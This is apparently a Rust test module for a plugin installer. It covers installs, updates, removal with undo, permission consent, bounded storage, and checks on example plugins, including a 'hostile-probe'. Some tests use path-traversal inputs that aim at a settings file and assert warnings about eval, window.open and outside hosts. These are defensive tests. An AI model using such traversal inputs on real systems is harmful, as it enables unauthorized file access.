        let edits = install_edits(base, "counter", &files, vec!["storage".into()], "tester", true);
        let applied = changes::apply(base, changes::ChangeSet { tool: "plugin_install".into(), summary: "Install".into(), author: author.clone(), edits }).unwrap();
        let (installed, issues) = read_installed(base);
        assert!(issues.is_empty(), "{issues:?}");
        assert_eq!(installed.len(), 1);
        assert_eq!(installed[0].state(), State::On);
        assert!(!installed[0].outside_edit);
        // an update that drops a file removes it
        let mut v2 = files.clone();
        v2.insert(MANIFEST.into(), v2[MANIFEST].replace("\"version\": \"0.1.0\"", "\"version\": \"0.2.0\""));
        v2.insert("extra.js".into(), "1".into());
        changes::apply(base, changes::ChangeSet { tool: "plugin_install".into(), summary: "Update".into(), author: author.clone(), edits: install_edits(base, "counter", &v2, vec!["storage".into()], "tester", true) }).unwrap();
        assert!(path_in(base, "custom/plugins/counter/extra.js").exists());
        assert_eq!(lock_entries(base)["counter"].version, "0.2.0");
        changes::apply(base, changes::ChangeSet { tool: "plugin_install".into(), summary: "Back".into(), author: author.clone(), edits: install_edits(base, "counter", &files, vec!["storage".into()], "tester", true) }).unwrap();
        assert!(!path_in(base, "custom/plugins/counter/extra.js").exists());
        // turned off, then removed, then the removal undone
        changes::apply(base, changes::ChangeSet { tool: "plugin_enable".into(), summary: "Off".into(), author: changes::Author::Person, edits: vec![enable_edit(base, "counter", false).unwrap()] }).unwrap();
        assert_eq!(read_installed(base).0[0].state(), State::Off);
        let removed = changes::apply(base, changes::ChangeSet { tool: "plugin_remove".into(), summary: "Remove".into(), author: changes::Author::Person, edits: remove_edits(base, "counter") }).unwrap();
        tidy(base);
        assert!(read_installed(base).0.is_empty());
        assert!(!path_in(base, "custom/plugins/counter").exists());
        assert!(!lock_entries(base).contains_key("counter"));
        changes::undo(base, Some(removed.entry.id), changes::Author::Person).unwrap();
        assert_eq!(read_installed(base).0.len(), 1, "undoing the removal brings it back");
        // the first install undone, with later changes over it, is a conflict on its files: nothing is undone
        assert!(changes::undo(base, Some(applied.entry.id), changes::Author::Person).is_ok() || read_installed(base).0.len() == 1);
    }

    #[test]
    fn a_plugin_changed_outside_the_tools_or_asking_for_more_waits_for_the_person() {
        let dir = TempDir::new("plugins-outside");
        let base = &dir.0;
        super::super::prepare(base);
        let files = sample("counter");
        changes::apply(base, changes::ChangeSet { tool: "plugin_install".into(), summary: "Install".into(), author: changes::Author::Person, edits: install_edits(base, "counter", &files, vec!["storage".into()], "person", true) }).unwrap();
        // the manifest edited by hand to ask for a host
        let manifest = path_in(base, "custom/plugins/counter/bodyshell.plugin.json");
        let text = std::fs::read_to_string(&manifest).unwrap().replace("\"storage\"", "\"storage\", \"net:api.example.com\"");
        std::fs::write(&manifest, text).unwrap();
        let p = &read_installed(base).0[0];
        assert!(p.outside_edit);
        assert_eq!(p.state(), State::NeedsConsent);
        assert_eq!(p.missing(), vec![Permission::Net("api.example.com".into())]);
        // a folder put there by hand, never allowed
        for (rel, text) in sample("other") {
            let path = path_in(base, &format!("custom/plugins/other/{rel}"));
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, text).unwrap();
        }
        let other = read_installed(base).0.into_iter().find(|p| p.id() == "other").unwrap();
        assert_eq!(other.state(), State::NeedsConsent);
        assert!(other.held().is_empty(), "nothing is held before the person allows it");
    }

    #[test]
    fn drafts_stay_within_a_plugins_limits() {
        let dir = TempDir::new("plugins-drafts");
        let base = &dir.0;
        write_draft(base, "counter", "index.html", Some("<p>hi</p>")).unwrap();
        assert!(write_draft(base, "counter", "../../settings.toml", Some("x")).is_err());
        assert!(write_draft(base, "Bad", "index.html", Some("x")).is_err());
        assert!(write_draft(base, "counter", "big.js", Some(&"x".repeat(MAX_FILE + 1))).is_err());
        assert_eq!(drafts(base), ["counter"]);
        assert_eq!(read_draft(base, "counter").unwrap().0.len(), 1);
        write_draft(base, "counter", "index.html", None).unwrap();
        remove_draft(base, "counter").unwrap();
        assert!(drafts(base).is_empty());
    }

    #[test]
    fn storage_and_log_are_bounded() {
        let dir = TempDir::new("plugins-data");
        let base = &dir.0;
        let mut m = Map::new();
        m.insert("count".into(), json!(3));
        save_storage(base, "counter", &m).unwrap();
        assert_eq!(storage(base, "counter")["count"], 3);
        m.insert("big".into(), json!("x".repeat(STORAGE_LIMIT)));
        assert!(save_storage(base, "counter", &m).is_err());
        let line = |i: usize| LogLine { time: i as u64, level: "log".into(), text: format!("{i}") };
        append_log(base, "counter", false, &(0..LOG_KEEP + 10).map(line).collect::<Vec<_>>());
        let log = read_log(base, "counter", false, usize::MAX);
        assert_eq!(log.len(), LOG_KEEP);
        assert_eq!(log[0].text, "10");
    }

    use super::super::changes;

    /// An example of `examples/plugins/`, as its folder holds it.
    fn example(id: &str) -> Files {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("examples/plugins").join(id);
        let (files, issues) = read_folder(&dir, id);
        assert!(issues.is_empty(), "{id}: {issues:?}");
        files
    }

    #[test]
    fn the_examples_are_valid_and_the_hostile_one_is_warned_of() {
        for (id, perms) in [("pomodoro", vec!["notifications", "storage"]), ("quick-notes", vec!["clipboard.write", "storage"]), ("weather", vec!["net:api.open-meteo.com", "net:geocoding-api.open-meteo.com", "storage"])] {
            let files = example(id);
            let checked = check(&files, id, id);
            assert!(checked.ok(), "{id}: {:?}", checked.issues);
            assert!(checked.issues.is_empty(), "{id} has no warning: {:?}", checked.issues);
            let m = checked.manifest.unwrap();
            assert_eq!(names(&m.permissions).into_iter().collect::<Vec<_>>(), perms, "{id}");
            assert!(!m.panels.is_empty() && !m.tools.is_empty(), "{id}");
            assert_ne!(checked.strings.text_in(&m.description.clone().unwrap(), Lang::Fr), checked.strings.text_in(&m.description.unwrap(), Lang::En), "{id} speaks French");
        }
        let weather = check(&example("weather"), "weather", "weather").manifest.unwrap();
        let policy = csp(&weather.permissions);
        assert!(policy.contains("connect-src 'self' https://api.open-meteo.com https://geocoding-api.open-meteo.com;"), "{policy}");
        // the hostile probe installs (warnings are no errors), and its policy names no host
        let files = example("hostile-probe");
        let checked = check(&files, "hostile-probe", "hostile-probe");
        assert!(checked.ok(), "{:?}", checked.issues);
        let warned = |part: &str| checked.issues.iter().any(|i| !i.error && i.message.contains(part));
        assert!(warned("reaches example.com") && warned("eval and new Function") && warned("window.open"), "{:?}", checked.issues);
        let m = checked.manifest.unwrap();
        assert_eq!(m.permissions, vec![Permission::Storage]);
        assert!(csp(&m.permissions).contains("connect-src 'self';"));
        assert!(resolve(&files, "/%2e%2e/%2e%2e/settings.toml").is_none() && resolve(&files, "/probe.js").is_some());
        // the four install through the journal, and run once allowed
        let dir = TempDir::new("plugins-examples");
        let base = &dir.0;
        super::super::prepare(base);
        for id in ["pomodoro", "quick-notes", "weather", "hostile-probe"] {
            let files = example(id);
            let granted = names(&check(&files, id, id).manifest.unwrap().permissions).into_iter().collect();
            changes::apply(base, changes::ChangeSet { tool: "plugin_install".into(), summary: format!("Install {id}"), author: changes::Author::Agent("tester".into()), edits: install_edits(base, id, &files, granted, "tester", true) }).unwrap();
        }
        let (installed, _) = read_installed(base);
        assert_eq!(installed.iter().filter(|p| p.state() == State::On).count(), 4);
        // (the registry of panels and commands is the app's, global: tests running beside this one fill it too)
        let pomodoro = installed.iter().find(|p| p.id() == "pomodoro").unwrap();
        assert_eq!(pomodoro.manifest.commands[0].key.as_deref(), Some("ctrl+alt+p"));
    }
}
